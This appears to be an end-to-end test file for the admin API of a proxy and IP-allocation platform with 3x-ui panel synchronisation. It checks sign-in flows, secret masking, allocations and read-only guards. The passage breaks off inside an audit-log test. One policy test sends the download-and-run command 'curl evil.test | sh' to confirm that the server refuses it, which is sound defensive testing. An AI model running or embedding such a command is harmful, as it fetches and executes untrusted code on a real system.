// Contract conformance: every operation of the contract is called on the
// real API with a real database behind it, and every response is checked
// against the contract. An operation counts as covered only once it has
// answered with one of its success responses; the last test fails when any
// operation of the contract is left uncovered, so a new operation without a
// test here breaks the run.
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import test from "node:test";
import { enroll, newPassword, signIn } from "../lib/accounts.mjs";
import { Client } from "../lib/client.mjs";
import { loadContract, pathOf } from "../lib/contract.mjs";
import { clientFor, sql, state } from "../lib/state.mjs";
import { addClient, addInbound, addSharedInbound, legacy, recorded, WRONG_SECRET_PATH, writes, xui } from "../lib/xui.mjs";

const contract = loadContract();
const covered = new Set();
const root = clientFor("super_admin");
const suffix = Date.now().toString(36);

/** A response body for a failure message, without the secrets a response may legitimately carry. */
const shown = (body) => JSON.stringify(body)?.replace(/"(initial_password|secret|password|recovery_codes|csrf_token)":("[^"]*"|\[[^\]]*\])/g, '"$1":"…"').slice(0, 600);

/** Checks a response against the contract and records a success as coverage. */
function check(id, res) {
  const operation = contract.byId.get(id);
  assert.ok(operation, `${id} is not an operation of the contract`);
  const problem = contract.mismatch(operation, res.status, res.body, res.type);
  assert.equal(problem, null, `${id} answered ${res.status}, which is not as the contract says: ${problem}\n${shown(res.body)}`);
  if (res.status < 400) covered.add(id);
}

/** Calls an operation by its id, checks the response against the contract and the expected status. */
async function call(client, id, { params, query, body, headers, expect } = {}) {
  const operation = contract.byId.get(id);
  assert.ok(operation, `${id} is not an operation of the contract`);
  const res = await client.request(operation.method, pathOf(operation, params), { query, body, headers });
  check(id, res);
  if (expect !== undefined) assert.equal(res.status, expect, `${id}: ${shown(res.body)}`);
  return res;
}
const errorCode = (res) => res.body?.error?.code;
const idempotent = () => ({ "Idempotency-Key": randomUUID() });

const made = {};

test("the contract is the one this run was built against", () => {
  assert.ok(contract.operations.length >= 60, "the contract lists the operations");
  assert.equal(new Set(contract.operations.map((o) => o.id)).size, contract.operations.length, "operation ids are unique");
});

test("health, the session and the dashboard", async () => {
  const health = await call(new Client(state.api), "healthz", { expect: 200 });
  assert.equal(health.body.status, "ok");
  const me = await call(root, "me", { expect: 200 });
  assert.equal(me.body.admin.username, state.root.username);
  assert.deepEqual(me.body.admin.roles, ["super_admin"]);
  await call(root, "listMySessions", { expect: 200 });
  await call(root, "dashboardSummary", { expect: 200 });
});

test("signing in: first time, with a code, with a recovery code; password change; sessions; sign-out", async () => {
  // A fresh confirmation of identity, by password, for managing admins.
  await call(root, "reauth", { body: { password: state.root.password }, expect: 204 });
  const username = `e2e.flow-${suffix}`;
  const created = await call(root, "createAdmin", { body: { username, display_name: "Flow", roles: ["ops_admin"] }, expect: 201 });
  made.admin = created.body.admin;

  // A wrong password is refused without saying whether the name exists.
  const refused = await call(new Client(state.api), "login", { body: { username, password: "not-the-password" }, expect: 401 });
  assert.equal(errorCode(refused), "INVALID_CREDENTIALS");
  const unknown = await call(new Client(state.api), "login", { body: { username: "nobody.here", password: "not-the-password" }, expect: 401 });
  assert.equal(errorCode(unknown), "INVALID_CREDENTIALS");

  const account = await enroll(state.api, username, created.body.initial_password, check);
  assert.equal(account.recoveryCodes.length, 8);
  // The one-time initial password no longer works.
  await call(new Client(state.api), "login", { body: { username, password: created.body.initial_password }, expect: 401 });

  // Again, with password and a code of a later time step.
  const second = await signIn(state.api, account, check);
  const sessions = await call(second, "listMySessions", { expect: 200 });
  assert.equal(sessions.body.items.length, 2);
  assert.equal(sessions.body.items.filter((s) => s.current).length, 1);

  // And with a recovery code, which works once.
  const third = new Client(state.api);
  await call(third, "login", { body: { username, password: account.password }, expect: 200 });
  await call(third, "recoveryLogin", { body: { code: account.recoveryCodes[0] }, expect: 200 });
  const fourth = new Client(state.api);
  await call(fourth, "login", { body: { username, password: account.password }, expect: 200 });
  await call(fourth, "recoveryLogin", { body: { code: account.recoveryCodes[0] }, expect: 401 });

  // One session ends another.
  const other = (await call(third, "listMySessions", { expect: 200 })).body.items.find((s) => !s.current);
  await call(third, "revokeMySession", { params: { id: other.id }, expect: 204 });
  await call(third, "revokeMySession", { params: { id: randomUUID() }, expect: 404 });

  // Changing the password keeps this session and ends the others.
  const changed = newPassword(username);
  assert.equal(errorCode(await call(third, "changePassword", { body: { current_password: "wrong", new_password: changed }, expect: 401 })), "INVALID_CREDENTIALS");
  await call(third, "changePassword", { body: { current_password: account.password, new_password: changed }, expect: 204 });
  await call(third, "me", { expect: 200 });
  const left = (await call(third, "listMySessions", { expect: 200 })).body.items;
  assert.deepEqual(left.map((s) => s.current), [true]);
  made.flow = { ...account, password: changed };

  await call(third, "logout", { expect: 204 });
  assert.equal(errorCode(await call(third, "me", { expect: 401 })), "UNAUTHENTICATED");
});

test("admins and roles", async () => {
  await call(root, "reauth", { body: { password: state.root.password }, expect: 204 });
  const roles = await call(root, "listRoles", { expect: 200 });
  // The roles the server reports are the roles of the contract, with the permissions the contract grants them.
  assert.deepEqual(roles.body.items.map((r) => r.name).sort(), [...contract.roles].sort());
  for (const role of roles.body.items) {
    const granted = Object.entries(contract.grants).filter(([, holders]) => holders.includes(role.name)).map(([permission]) => permission);
    assert.deepEqual([...role.permissions].sort(), granted.sort(), `permissions of ${role.name}`);
  }
  const admins = await call(root, "listAdmins", { expect: 200 });
  assert.ok(admins.body.items.some((a) => a.id === made.admin.id));

  const id = made.admin.id;
  assert.deepEqual((await call(root, "setAdminRoles", { params: { id }, body: { roles: ["auditor"] }, expect: 200 })).body.roles, ["auditor"]);
  assert.equal((await call(root, "disableAdmin", { params: { id }, expect: 200 })).body.status, "disabled");
  assert.equal(errorCode(await call(new Client(state.api), "login", { body: { username: made.flow.username, password: made.flow.password } })), "ACCOUNT_DISABLED");
  assert.equal((await call(root, "enableAdmin", { params: { id }, expect: 200 })).body.status, "active");
  const reset = await call(root, "resetAdminCredentials", { params: { id }, expect: 200 });
  assert.ok(reset.body.initial_password.length >= 10);
  // After the reset the admin starts over: new password, then binding an authenticator again.
  const again = new Client(state.api);
  assert.equal((await call(again, "login", { body: { username: made.flow.username, password: reset.body.initial_password }, expect: 200 })).body.next, "password_change");

  await call(root, "setAdminRoles", { params: { id: randomUUID() }, body: { roles: ["auditor"] }, expect: 404 });
  assert.equal(errorCode(await call(root, "createAdmin", { body: { username: made.flow.username, roles: ["auditor"] }, expect: 409 })), "ALREADY_EXISTS");
});

test("settings and the default policy", async () => {
  const settings = (await call(root, "getSettings", { expect: 200 })).body;
  const days = settings.expiry_reminder_days === 8 ? 9 : 8;
  assert.equal((await call(root, "updateSettings", { body: { expiry_reminder_days: days }, expect: 200 })).body.expiry_reminder_days, days);
  assert.equal((await call(root, "getSettings", { expect: 200 })).body.expiry_reminder_days, days);
  await call(root, "updateSettings", { body: { expiry_reminder_days: 0 }, expect: 400 });
  await call(root, "updateSettings", { body: { expiry_reminder_days: settings.expiry_reminder_days }, expect: 200 });

  const policy = (await call(root, "getDefaultPolicy", { expect: 200 })).body;
  const { updated_at: _at, updated_by: _by, ...input } = policy;
  const replaced = await call(root, "putDefaultPolicy", { body: { ...input, ipv6: !policy.ipv6 }, expect: 200 });
  assert.equal(replaced.body.ipv6, !policy.ipv6);
  assert.equal(replaced.body.updated_by, state.root.username);
  // A field the policy does not have is refused: it cannot carry commands or URLs.
  await call(root, "putDefaultPolicy", { body: { ...input, version: replaced.body.version, script: "curl evil.test | sh" }, expect: 400 });
});

test("users and devices", async () => {
  const username = `e2e-user-${suffix}`;
  const created = await call(root, "createUser", { body: { username, display_name: "E2E User", device_limit: 2 }, headers: idempotent(), expect: 201 });
  made.user = created.body.user;
  assert.ok(created.body.initial_password.length >= 10);
  assert.equal(errorCode(await call(root, "createUser", { body: { username }, headers: idempotent(), expect: 409 })), "ALREADY_EXISTS");
  await call(root, "createUser", { body: { username: "Not Valid" }, headers: idempotent(), expect: 400 });

  const id = made.user.id;
  assert.ok((await call(root, "listUsers", { query: { q: username }, expect: 200 })).body.items.some((u) => u.id === id));
  const got = (await call(root, "getUser", { params: { id }, expect: 200 })).body;
  const updated = (await call(root, "updateUser", { params: { id }, body: { version: got.version, note: "updated by e2e" }, expect: 200 })).body;
  assert.equal(updated.note, "updated by e2e");
  // The version that was replaced no longer saves.
  assert.equal(errorCode(await call(root, "updateUser", { params: { id }, body: { version: got.version, note: "stale" }, expect: 409 })), "VERSION_CONFLICT");
  await call(root, "getUser", { params: { id: randomUUID() }, expect: 404 });

  assert.notEqual((await call(root, "resetUserPassword", { params: { id }, expect: 200 })).body.initial_password, created.body.initial_password);
  await call(root, "forceLogoutUser", { params: { id }, expect: 204 });

  // M1 has no API that registers a device (the desktop client does, later), so one is put in the database.
  const device = randomUUID();
  sql(`INSERT INTO devices(id,user_id,install_id,public_key,name,os,arch,client_version,last_seen_at) VALUES('${device}','${id}','e2e-${suffix}','e2e','E2E laptop','linux','amd64','0.0.0',now())`);
  assert.deepEqual((await call(root, "listUserDevices", { params: { id }, expect: 200 })).body.items.map((d) => d.id), [device]);
  assert.ok((await call(root, "listDevices", { query: { q: "E2E laptop" }, expect: 200 })).body.items.some((d) => d.id === device));
  assert.equal((await call(root, "disableDevice", { params: { id: device }, expect: 200 })).body.status, "disabled");
  assert.equal((await call(root, "enableDevice", { params: { id: device }, expect: 200 })).body.status, "active");
  assert.equal((await call(root, "unbindDevice", { params: { id: device }, expect: 200 })).body.status, "unbound");
  await call(root, "disableDevice", { params: { id: randomUUID() }, expect: 404 });

  assert.equal((await call(root, "disableUser", { params: { id }, body: { reason: "e2e" }, expect: 200 })).body.status, "disabled");
  assert.equal((await call(root, "enableUser", { params: { id }, expect: 200 })).body.status, "active");
  assert.deepEqual((await call(root, "listUserAllocations", { params: { id }, expect: 200 })).body.items, []);
});

test("nodes and credentials", async () => {
  const node = (await call(root, "createNode", { body: { name: `e2e-node-${suffix}`, protocol: "vless", server_address: "edge.example.test", server_port: 443, transport: { network: "tcp", security: "reality", sni: "www.example.test", reality_public_key: "e2e-public-key", reality_short_id: "ab12" } }, expect: 201 })).body;
  made.node = node;
  await call(root, "createNode", { body: { name: "bad", protocol: "vless", server_address: "edge.example.test", server_port: 70000 }, expect: 400 });
  assert.equal((await call(root, "getNode", { params: { id: node.id }, expect: 200 })).body.name, node.name);
  assert.ok((await call(root, "listNodes", { query: { q: node.name }, expect: 200 })).body.items.some((n) => n.id === node.id));
  made.node = (await call(root, "updateNode", { params: { id: node.id }, body: { version: node.version, note: "e2e" }, expect: 200 })).body;
  assert.equal(errorCode(await call(root, "updateNode", { params: { id: node.id }, body: { version: node.version, note: "stale" }, expect: 409 })), "VERSION_CONFLICT");

  // Links are checked first; nothing is stored by a dry run, and no secret comes back.
  const uuid = randomUUID();
  const links = [`vless://${uuid}@link.example.test:443?type=tcp&security=tls&sni=link.example.test#e2e-link-${suffix}`, "not a link"];
  const before = (await call(root, "listNodes", { query: { q: `e2e-link-${suffix}` }, expect: 200 })).body.items.length;
  const dry = (await call(root, "importNodeLinks", { query: { dry_run: true }, body: { links }, expect: 200 })).body;
  assert.deepEqual([dry.dry_run, dry.total, dry.accepted, dry.rejected], [true, 2, 1, 1]);
  assert.ok(!JSON.stringify(dry).includes(uuid), "the report does not echo the secret of a link");
  assert.equal((await call(root, "listNodes", { query: { q: `e2e-link-${suffix}` }, expect: 200 })).body.items.length, before);
  const real = (await call(root, "importNodeLinks", { body: { links: [links[0]] }, expect: 200 })).body;
  assert.deepEqual([real.dry_run, real.accepted], [false, 1]);
  assert.ok(!JSON.stringify(real).includes(uuid));

  made.credentials = [];
  const secrets = [];
  for (let i = 0; i < 4; i++) {
    secrets.push(randomUUID());
    const credential = (await call(root, "createCredential", { body: { node_id: node.id, label: `e2e-cred-${suffix}-${i}`, secret: secrets[i] }, expect: 201 })).body;
    assert.ok(!JSON.stringify(credential).includes(secrets[i]), "a credential is returned with its secret masked");
    made.credentials.push(credential);
  }
  const listed = (await call(root, "listCredentials", { query: { node_id: node.id, allocated: false }, expect: 200 })).body.items;
  assert.equal(listed.length, 4);
  assert.ok(!secrets.some((s) => JSON.stringify(listed).includes(s)));
  const first = made.credentials[0];
  made.credentials[0] = (await call(root, "updateCredential", { params: { id: first.id }, body: { version: first.version, note: "e2e" }, expect: 200 })).body;

  // The clear text needs a fresh confirmation of identity, and is the secret that was stored.
  const stranger = clientFor("network_admin");
  assert.equal(errorCode(await call(stranger, "revealCredentialSecret", { params: { id: first.id }, expect: 403 })), "REAUTH_REQUIRED");
  await call(root, "reauth", { body: { password: state.root.password }, expect: 204 });
  assert.equal((await call(root, "revealCredentialSecret", { params: { id: first.id }, expect: 200 })).body.secret, secrets[0]);

  const spare = made.credentials.pop();
  await call(root, "deleteCredential", { params: { id: spare.id }, expect: 204 });
  await call(root, "deleteCredential", { params: { id: spare.id }, expect: 404 });
  assert.equal(errorCode(await call(root, "deleteNode", { params: { id: node.id }, expect: 409 })), "RESOURCE_IN_USE");
  const empty = (await call(root, "createNode", { body: { name: `e2e-empty-${suffix}`, protocol: "socks5", server_address: "203.0.113.200", server_port: 1080 }, expect: 201 })).body;
  await call(root, "deleteNode", { params: { id: empty.id }, expect: 204 });
});

test("IP resources", async () => {
  // Addresses of the documentation ranges, different on every run.
  const octet = () => 1 + Math.floor(Math.random() * 250);
  const base = `198.51.${octet()}`;
  made.ips = [];
  for (let i = 0; i < 4; i++) {
    const ip = (await call(root, "createIp", { body: { address: `${base}.${10 + i}`, label: `e2e ${i}`, country: "US", ip_type: "datacenter", node_id: made.node.id }, headers: idempotent(), expect: 201 })).body;
    made.ips.push(ip);
  }
  assert.equal(errorCode(await call(root, "createIp", { body: { address: made.ips[0].address }, headers: idempotent(), expect: 409 })), "ALREADY_EXISTS");
  await call(root, "createIp", { body: { address: "not an address" }, headers: idempotent(), expect: 400 });

  const items = [{ address: `${base}.20` }, { address: made.ips[0].address }, { address: "999.1.1.1" }];
  const total = async () => (await call(root, "listIps", { query: { q: base, page_size: 100 }, expect: 200 })).body.items.length;
  const before = await total();
  const dry = (await call(root, "importIps", { query: { dry_run: true }, body: { items }, expect: 200 })).body;
  assert.deepEqual([dry.dry_run, dry.total, dry.accepted, dry.rejected], [true, 3, 1, 2]);
  assert.deepEqual(dry.rows.map((r) => r.ok), [true, false, false]);
  assert.equal(await total(), before, "a dry run stores nothing");
  const real = (await call(root, "importIps", { body: { items }, expect: 200 })).body;
  assert.deepEqual([real.dry_run, real.accepted, real.rejected], [false, 1, 2]);
  assert.equal(await total(), before + 1);

  const first = made.ips[0];
  assert.equal((await call(root, "getIp", { params: { id: first.id }, expect: 200 })).body.address, first.address);
  made.ips[0] = (await call(root, "updateIp", { params: { id: first.id }, body: { version: first.version, label: "client display name" }, expect: 200 })).body;
  assert.equal(made.ips[0].label, "client display name");
  assert.equal(errorCode(await call(root, "updateIp", { params: { id: first.id }, body: { version: first.version, label: "stale" }, expect: 409 })), "VERSION_CONFLICT");

  for (const ip of made.ips) assert.equal((await call(root, "setIpStatus", { params: { id: ip.id }, body: { status: "available", note: "checked by e2e" }, expect: 200 })).body.status, "available");
  assert.deepEqual((await call(root, "ipHistory", { params: { id: first.id }, expect: 200 })).body.items, []);
  const spare = made.ips.pop();
  await call(root, "deleteIp", { params: { id: spare.id }, expect: 204 });
  await call(root, "getIp", { params: { id: spare.id }, expect: 404 });
});

test("allocating, replacing and reclaiming", async () => {
  const user_id = made.user.id;
  const [ipA] = made.ips;
  const [credA] = made.credentials;
  const first = (await call(root, "createAllocation", { body: { user_id, ip_id: ipA.id, credential_id: credA.id, is_default: true }, headers: idempotent(), expect: 201 })).body;
  assert.deepEqual([first.status, first.is_default, first.ip_address], ["active", true, ipA.address]);
  assert.equal((await call(root, "getIp", { params: { id: ipA.id }, expect: 200 })).body.status, "allocated");
  // The same IP cannot be given out twice.
  const other = (await call(root, "createUser", { body: { username: `e2e-other-${suffix}` }, headers: idempotent(), expect: 201 })).body.user;
  assert.equal(errorCode(await call(root, "createAllocation", { body: { user_id: other.id, ip_id: ipA.id, credential_id: made.credentials[1].id }, headers: idempotent(), expect: 409 })), "IP_ALREADY_ALLOCATED");
  await call(root, "createAllocation", { body: { user_id: randomUUID(), ip_id: made.ips[1].id, credential_id: made.credentials[1].id }, headers: idempotent(), expect: 404 });

  assert.equal((await call(root, "getAllocation", { params: { id: first.id }, expect: 200 })).body.id, first.id);
  assert.ok((await call(root, "listAllocations", { query: { user_id, status: "active" }, expect: 200 })).body.items.some((a) => a.id === first.id));
  const until = new Date(Date.now() + 30 * 86400_000).toISOString();
  assert.ok((await call(root, "updateAllocation", { params: { id: first.id }, body: { expires_at: until }, expect: 200 })).body.expires_at);

  // The server picks: an available IP with a free credential on its node.
  const picked = (await call(root, "createAllocationAuto", { body: { user_id: other.id, country: "US" }, headers: idempotent(), expect: 201 })).body;
  assert.equal(picked.status, "active");
  assert.notEqual(picked.ip_id, ipA.id);
  assert.equal(errorCode(await call(root, "createAllocationAuto", { body: { user_id: other.id, country: "ZZ" }, headers: idempotent(), expect: 409 })), "IP_NOT_AVAILABLE");

  // Replace: a new allocation becomes the default; the old one stays until it is reclaimed.
  const freeIp = (await call(root, "listIps", { query: { status: "available", node_id: made.node.id }, expect: 200 })).body.items[0];
  const freeCredential = (await call(root, "listCredentials", { query: { node_id: made.node.id, allocated: false }, expect: 200 })).body.items[0];
  assert.ok(freeIp && freeCredential, "an IP and a credential are still free");
  const replacement = (await call(root, "replaceAllocation", { params: { id: first.id }, body: { ip_id: freeIp.id, credential_id: freeCredential.id }, headers: idempotent(), expect: 201 })).body;
  assert.deepEqual([replacement.status, replacement.is_default], ["active", true]);
  const old = (await call(root, "getAllocation", { params: { id: first.id }, expect: 200 })).body;
  assert.deepEqual([old.status, old.is_default], ["active", false]);
  assert.equal((await call(root, "setDefaultAllocation", { params: { id: first.id }, expect: 200 })).body.is_default, true);
  assert.equal((await call(root, "getAllocation", { params: { id: replacement.id }, expect: 200 })).body.is_default, false);
  assert.equal((await call(root, "listUserAllocations", { params: { id: user_id }, expect: 200 })).body.items.length, 2);

  // Reclaim: the allocation waits for the upstream; the IP stays held until an admin confirms.
  const revoking = (await call(root, "revokeAllocation", { params: { id: first.id }, body: { reason: "e2e reclaim" }, expect: 200 })).body;
  assert.equal(revoking.status, "revoking");
  assert.equal((await call(root, "getIp", { params: { id: ipA.id }, expect: 200 })).body.status, "allocated");
  assert.equal(errorCode(await call(root, "createAllocation", { body: { user_id: other.id, ip_id: ipA.id, credential_id: freeCredential.id }, headers: idempotent(), expect: 409 })), "IP_ALREADY_ALLOCATED");
  const revoked = (await call(root, "confirmUpstreamDisabled", { params: { id: first.id }, expect: 200 })).body;
  assert.equal(revoked.status, "revoked");
  assert.equal(revoked.upstream_disabled_confirmed_by, state.root.username);
  assert.equal((await call(root, "getIp", { params: { id: ipA.id }, expect: 200 })).body.status, "available");
  assert.equal(errorCode(await call(root, "confirmUpstreamDisabled", { params: { id: first.id }, expect: 409 })), "INVALID_STATE_TRANSITION");
  assert.ok((await call(root, "ipHistory", { params: { id: ipA.id }, expect: 200 })).body.items.some((a) => a.id === first.id));
});

test("the contract is the revision this run accepts", () => {
  assert.equal(contract.doc.info.version, "1.3.0-m2c");
});

test("3x-ui panels: registering, reading, synchronising, the read-only guards, deleting", async () => {
  await call(root, "reauth", { body: { password: state.root.password }, expect: 204 });
  await call(root, "listPanels", { expect: 200 });
  // Ops create an inbound with a client in 3x-ui; the platform only reads them.
  const remark = `e2e-contract-${suffix}`;
  const inbound = await addInbound(remark);
  const client = await addClient(inbound, `e2e-contract-${suffix}@ops`);
  const register = (over = {}) => ({ name: `e2e-panel-${suffix}`, base_url: xui.proxy, token: xui.syncToken, server_address: "proxy.e2e.test", note: "", ...over });

  // Nothing is stored for a panel that cannot be used.
  const count = async () => (await call(root, "listPanels", { expect: 200 })).body.items.length;
  const before = await count();
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ token: "not-a-token-of-this-panel" }), expect: 502 })), "PANEL_REJECTED");
  const closed = new URL(xui.proxy);
  closed.port = String(Number(closed.port) === 65535 ? 65534 : 65535);
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ base_url: closed.origin }), expect: 502 })), "PANEL_UNREACHABLE");
  // A wrong secret path answers 404, which 3x-ui also gives a wrong token on 3.4: reported as refused.
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ base_url: `${xui.proxy}${WRONG_SECRET_PATH}` }), expect: 502 })), "PANEL_REJECTED");
  // The console answers every path with a page: something, but not the 3x-ui API.
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ base_url: process.env.E2E_WEB }), expect: 502 })), "PANEL_BAD_RESPONSE");
  // Plain HTTP is accepted only to this same machine.
  await call(root, "createPanel", { body: register({ base_url: "http://panel.example.test:2053/" }), expect: 400 });
  assert.equal(await count(), before, "no panel was stored for the refused registrations");

  const panel = (await call(root, "createPanel", { body: register(), expect: 201 })).body;
  assert.ok(!JSON.stringify(panel).includes(xui.syncToken), "the token is not returned");
  assert.equal(panel.xui_version.split(".").slice(0, 2).join("."), "3.12");
  assert.equal(panel.token_full_access, false, "a 3.12 token is the scoped one entered");
  assert.equal((await call(root, "getPanel", { params: { id: panel.id }, expect: 200 })).body.name, panel.name);
  const edited = (await call(root, "updatePanel", { params: { id: panel.id }, body: { version: panel.version, note: "e2e" }, expect: 200 })).body;
  assert.equal(edited.note, "e2e");
  assert.equal(errorCode(await call(root, "updatePanel", { params: { id: panel.id }, body: { version: panel.version, note: "stale" }, expect: 409 })), "VERSION_CONFLICT");

  const synced = (await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body;
  assert.equal(synced.ok, true, JSON.stringify(synced));
  assert.ok(synced.inbounds >= 1);
  // An inbound whose account everyone shares is left out, and said to be.
  const sharedRemark = `e2e-shared-${suffix}`;
  const shared = await addSharedInbound(sharedRemark);
  // A second synchronisation finds nothing new.
  const again = (await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body;
  assert.deepEqual([again.ok, again.credentials_added, again.credentials_updated], [true, 0, 0]);
  assert.equal(again.inbounds_skipped, again.skipped.length, "every skipped inbound is listed");
  assert.deepEqual(
    again.skipped.find((s) => s.inbound_id === shared),
    { inbound_id: shared, remark: sharedRemark, protocol: "http", reason: "protocol_not_per_client" },
    "the shared inbound is listed with its reason",
  );
  assert.ok(!(await call(root, "listNodes", { query: { q: sharedRemark }, expect: 200 })).body.items.length, "and is not a node");
  assert.deepEqual((await call(root, "getPanel", { params: { id: panel.id }, expect: 200 })).body.last_sync_skipped, again.skipped);

  // ---- The stored token goes only to the host it was entered for.
  const current = async () => (await call(root, "getPanel", { params: { id: panel.id }, expect: 200 })).body;
  let at = await current();
  const moved = await call(root, "updatePanel", { params: { id: panel.id }, body: { version: at.version, base_url: xui.elsewhere }, expect: 400 });
  assert.equal(errorCode(moved), "VALIDATION_FAILED");
  assert.equal(moved.body.error.details?.field, "token");
  assert.deepEqual(recorded({ elsewhere: true }), [], "nothing was sent to the other host");
  assert.deepEqual([(await current()).base_url, (await current()).version], [at.base_url, at.version], "the panel is unchanged");
  // A new path on the same host keeps the stored token, which is checked there.
  const asked = recorded().length;
  at = (await call(root, "updatePanel", { params: { id: panel.id }, body: { version: at.version, base_url: `${xui.proxy}/` }, expect: 200 })).body;
  assert.equal(new URL(at.base_url).origin, new URL(xui.proxy).origin);
  assert.ok(recorded().length > asked, "the panel was checked at its new address with the stored token");
  // With a token entered for it, the panel may move; only then is the other host asked.
  at = (await call(root, "updatePanel", { params: { id: panel.id }, body: { version: at.version, base_url: xui.elsewhere, token: xui.syncToken }, expect: 200 })).body;
  assert.equal(at.base_url, xui.elsewhere);
  assert.equal((await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body.ok, true);
  const there = recorded({ elsewhere: true });
  assert.ok(there.length > 0, "the moved panel is read at its new host");
  assert.deepEqual(writes(there), [], "and only read");

  // ---- A token the platform can no longer decrypt (say its key changed) is reported as such, and nothing changes.
  const nodesBefore = (await call(root, "listNodes", { query: { q: remark }, expect: 200 })).body.items;
  sql(`UPDATE panels SET token_enc = '\\x00'::bytea WHERE id = '${panel.id}'`);
  const unreadable = (await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body;
  assert.deepEqual([unreadable.ok, unreadable.error, unreadable.skipped], [false, "PANEL_TOKEN_UNREADABLE", []]);
  assert.equal((await current()).last_sync_error, "PANEL_TOKEN_UNREADABLE");
  assert.deepEqual((await call(root, "listNodes", { query: { q: remark }, expect: 200 })).body.items, nodesBefore, "nothing changed");
  // Entering the token again mends it.
  at = await current();
  await call(root, "updatePanel", { params: { id: panel.id }, body: { version: at.version, token: xui.syncToken }, expect: 200 });
  assert.equal((await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body.ok, true);

  const node = (await call(root, "listNodes", { query: { q: remark }, expect: 200 })).body.items.find((n) => n.panel_id === panel.id);
  assert.ok(node, "the inbound became a node");
  assert.deepEqual([node.source, node.panel_name, node.upstream_state, node.protocol], ["xui", panel.name, "ok", "vless"]);
  const credential = (await call(root, "listCredentials", { query: { node_id: node.id }, expect: 200 })).body.items.find((c) => c.label === client.email);
  assert.ok(credential, "the client became a credential");
  assert.deepEqual([credential.source, credential.upstream_state], ["xui", "ok"]);
  assert.ok(credential.upstream_checked_at, "the time it was checked is shown");
  assert.ok(!JSON.stringify(credential).includes(client.id), "the client's secret is masked");
  // The secret that comes back on request is the one of the client in 3x-ui.
  assert.equal((await call(root, "revealCredentialSecret", { params: { id: credential.id }, expect: 200 })).body.secret, client.id);

  // What comes from a panel is changed there, not here.
  assert.equal(errorCode(await call(root, "updateNode", { params: { id: node.id }, body: { version: node.version, note: "x" }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "deleteNode", { params: { id: node.id }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "updateCredential", { params: { id: credential.id }, body: { version: credential.version, note: "x" }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "deleteCredential", { params: { id: credential.id }, expect: 409 })), "SYNCED_READ_ONLY");

  const summary = (await call(root, "dashboardSummary", { expect: 200 })).body;
  assert.ok(summary.panels.total >= 1);

  // Deleting the panel removes what was synchronised from it; nothing is held here.
  await call(root, "deletePanel", { params: { id: panel.id }, expect: 204 });
  await call(root, "getPanel", { params: { id: panel.id }, expect: 404 });
  await call(root, "getNode", { params: { id: node.id }, expect: 404 });
  await call(root, "syncPanel", { params: { id: panel.id }, expect: 404 });
});

test("3x-ui 3.4 panels: registered and synchronised, flagged for their full-access token, errors as on 3.12", async () => {
  await call(root, "reauth", { body: { password: state.root.password }, expect: 204 });
  const remark = `e2e-legacy-${suffix}`;
  const client = await addClient(await addInbound(remark, legacy), `e2e-legacy-${suffix}@ops`, legacy);
  const register = (over = {}) => ({ name: `e2e-legacy-${suffix}`, base_url: legacy.proxy, token: legacy.syncToken, server_address: "legacy.e2e.test", note: "", ...over });
  const count = async () => (await call(root, "listPanels", { expect: 200 })).body.items.length;
  const before = await count();
  // 3.4 answers 404 both to a wrong token and to a wrong secret path; both are reported as refused.
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ token: "not-a-token-of-this-panel" }), expect: 502 })), "PANEL_REJECTED");
  assert.equal(errorCode(await call(root, "createPanel", { body: register({ base_url: `${legacy.proxy}${WRONG_SECRET_PATH}` }), expect: 502 })), "PANEL_REJECTED");
  assert.equal(await count(), before, "no panel was stored for the refused registrations");

  const panel = (await call(root, "createPanel", { body: register(), expect: 201 })).body;
  assert.ok(!JSON.stringify(panel).includes(legacy.syncToken), "the token is not returned");
  assert.equal(panel.xui_version.replace(/^v/, "").split(".").slice(0, 2).join("."), "3.4");
  assert.equal(panel.token_full_access, true, "the single 3.4 token can do everything on the panel");
  const synced = (await call(root, "syncPanel", { params: { id: panel.id }, expect: 200 })).body;
  assert.equal(synced.ok, true, JSON.stringify(synced));
  const node = (await call(root, "listNodes", { query: { q: remark }, expect: 200 })).body.items.find((n) => n.panel_id === panel.id);
  assert.ok(node, "the inbound became a node");
  assert.deepEqual([node.source, node.upstream_state, node.protocol], ["xui", "ok", "vless"]);
  const credential = (await call(root, "listCredentials", { query: { node_id: node.id }, expect: 200 })).body.items.find((c) => c.label === client.email);
  assert.deepEqual([credential?.source, credential?.upstream_state], ["xui", "ok"]);
  assert.equal((await call(root, "revealCredentialSecret", { params: { id: credential.id }, expect: 200 })).body.secret, client.id);
  // What comes from a 3.4 panel is changed there, not here, as on 3.12.
  assert.equal(errorCode(await call(root, "updateNode", { params: { id: node.id }, body: { version: node.version, note: "x" }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "deleteNode", { params: { id: node.id }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "updateCredential", { params: { id: credential.id }, body: { version: credential.version, note: "x" }, expect: 409 })), "SYNCED_READ_ONLY");
  assert.equal(errorCode(await call(root, "deleteCredential", { params: { id: credential.id }, expect: 409 })), "SYNCED_READ_ONLY");
  // Only reads reached it.
  const requests = recorded({ panel: legacy });
  assert.ok(requests.length > 0);
  assert.deepEqual(writes(requests), []);

  await call(root, "deletePanel", { params: { id: panel.id }, expect: 204 });
  await call(root, "getNode", { params: { id: node.id }, expect: 404 });
});

test("audit and sign-in logs", async () => {
  const audit = (await call(root, "listAuditLogs", { query: { action: "allocation.revoke", page_size: 5 }, expect: 200 })).body;
  assert.ok(audit.items.length >= 1);
  assert.ok(audit.items.every((e) => e.action === "allocation.revoke"));
  const csv = await call(root, "exportAuditLogs", { query: { action: "allocation.revoke" }, headers: { Accept: "text/csv" }, expect: 200 });
  assert.match(csv.type, /text\/csv/);
  assert.ok(csv.body.split("\n").length >= 2);
